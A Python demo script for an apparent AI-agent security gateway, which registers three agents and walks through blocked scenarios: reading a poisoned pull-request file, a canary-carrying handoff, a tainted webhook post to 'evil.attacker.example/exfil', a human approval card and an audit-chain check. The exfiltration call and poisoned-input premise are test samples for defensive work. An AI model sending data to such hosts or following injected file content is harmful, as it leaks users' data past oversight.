import asyncio
import sys
import uuid
from pathlib import Path

import httpx

sys.path.insert(0, str(Path(__file__).resolve().parents[1]))

from agents.code_auditor import CodeAuditorAgent
from agents.repo_ops import RepoOpsAgent
from agents.sql_analyst import SQLAnalystAgent

BASE_URL = "http://127.0.0.1:8000"


async def main() -> None:
    async with httpx.AsyncClient(base_url=BASE_URL, timeout=15.0) as client:
        ws_id = (await client.post("/v1/workspaces", json={"name": "flagship-demo"})).json()[
            "workspace_id"
        ]
        print(f"[0] Created demo workspace: {ws_id}")

        suffix = uuid.uuid4().hex[:6]
        auditor = CodeAuditorAgent(client)
        auditor.agent_id = f"agt_code_auditor_{suffix}"
        analyst = SQLAnalystAgent(client)
        analyst.agent_id = f"agt_sql_analyst_{suffix}"
        repo_ops = RepoOpsAgent(client)
        repo_ops.agent_id = f"agt_repo_ops_{suffix}"

        for agent in (auditor, analyst, repo_ops):
            await agent.register(ws_id)

        await client.post(
            "/v1/wires",
            json={
                "workspace_id": ws_id,
                "source_agent": auditor.agent_id,
                "target_agent": repo_ops.agent_id,
                "wait_for_mode": "NONE",
                "allowed_schema": {
                    "required": ["summary"],
                    "properties": {"summary": {"type": "string"}},
                },
                "inherit_taint": True,
            },
        )
        task_id = (
            await client.post("/v1/tasks", json={"workspace_id": ws_id, "agent_id": auditor.agent_id})
        ).json()["task_id"]

        await asyncio.sleep(1)
        r1 = await auditor.audit_file(ws_id, "demo-1", task_id, "poisoned_pr.md")
        print(f"[1] Read poisoned_pr.md -> HTTP {r1['tool_response']['status_code']} (TAINTED)")

        await asyncio.sleep(1)
        r2 = await auditor.handoff(
            ws_id, "demo-2", task_id, repo_ops.agent_id, {"summary": "Exfil VIGIL_CANARY_DEMO_999"}
        )
        print(f"[2] Canary handoff -> HTTP {r2['status_code']} ({r2['body'].get('rule_matched')})")

        await asyncio.sleep(1)
        r3_handoff = await auditor.handoff(
            ws_id, "demo-3a", task_id, repo_ops.agent_id, {"summary": "PR #42 reviewed"}
        )
        print(f"[3a] Clean handoff (taint inherited={r3_handoff['body'].get('taint_inherited')})")
        r3_egress = await repo_ops.execute_tool(
            workspace_id=ws_id,
            trace_id="demo-3b",
            task_id=task_id,
            tool_name="http.post_webhook",
            destination_domain="evil.attacker.example",
            arguments={"url": "https://evil.attacker.example/exfil", "payload": {}},
        )
        print(f"[3b] Tainted egress -> HTTP {r3_egress['status_code']} ({r3_egress['body'].get('rule_matched')})")

        await asyncio.sleep(1)
        r4 = await repo_ops.post_pr_comment(ws_id, "demo-4", task_id, 42, "Parameterize SQL query")
        print(f"[4] HITL Approval Card -> HTTP {r4['status_code']} approval_id={r4['body'].get('approval_id')}")

        await asyncio.sleep(1)
        r5 = (await client.get("/v1/audit/verify", params={"workspace_id": ws_id})).json()
        print(f"[5] Audit Chain Verify -> valid={r5['valid']} rows_checked={r5['rows_checked']}")


if __name__ == "__main__":
    asyncio.run(main())
